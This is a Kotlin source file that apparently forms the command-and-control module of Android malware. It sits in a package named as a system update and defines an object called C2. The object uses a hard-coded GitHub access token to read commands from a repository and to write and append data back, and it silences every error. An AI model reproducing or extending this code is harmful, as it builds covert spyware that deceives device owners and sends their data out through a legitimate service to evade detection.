package com.android.systemupdate

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import android.util.Base64
import java.util.concurrent.TimeUnit

object C2 {
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(10, TimeUnit.SECONDS)
        .build()

    fun read(path: String): String? {
        val url = "https://api.github.com/repos/${Cfg.OWNER}/${Cfg.REPO}/contents/$path"
        val req = Request.Builder().url(url)
            .header("Authorization", "Bearer ${Cfg.PAT}")
            .header("User-Agent", "wye-agent")
            .header("Accept", "application/vnd.github+json")
            .build()
        return try {
            client.newCall(req).execute().use { r ->
                if (!r.isSuccessful) return null
                val body = JSONObject(r.body!!.string())
                val b64 = body.getString("content").replace("\n", "")
                String(Base64.decode(b64, Base64.DEFAULT)).trim()
            }
        } catch (_: Exception) { null }
    }

    fun write(path: String, content: String, msg: String = "agent") {
        try {
            var sha: String? = null
            val headReq = Request.Builder()
                .url("https://api.github.com/repos/${Cfg.OWNER}/${Cfg.REPO}/contents/$path")
                .header("Authorization", "Bearer ${Cfg.PAT}")
                .header("User-Agent", "wye-agent")
                .header("Accept", "application/vnd.github+json")
                .build()
            client.newCall(headReq).execute().use { r ->
                if (r.isSuccessful) sha = JSONObject(r.body!!.string()).optString("sha", null)
            }
            val b64 = Base64.encodeToString(content.toByteArray(), Base64.NO_WRAP)
            val json = JSONObject().apply {
                put("message", msg)
                put("content", b64)
                if (sha != null) put("sha", sha)
            }
            val body = json.toString().toRequestBody("application/json".toMediaType())
            val putReq = Request.Builder()
                .url("https://api.github.com/repos/${Cfg.OWNER}/${Cfg.REPO}/contents/$path")
                .put(body)
                .header("Authorization", "Bearer ${Cfg.PAT}")
                .header("User-Agent", "wye-agent")
                .header("Accept", "application/vnd.github+json")
                .build()
            client.newCall(putReq).execute().close()
        } catch (_: Exception) {}
    }

    fun append(path: String, line: String) {
        val cur = read(path) ?: ""
        write(path, if (cur.isEmpty()) line else "$cur\n$line", "append")
    }
}
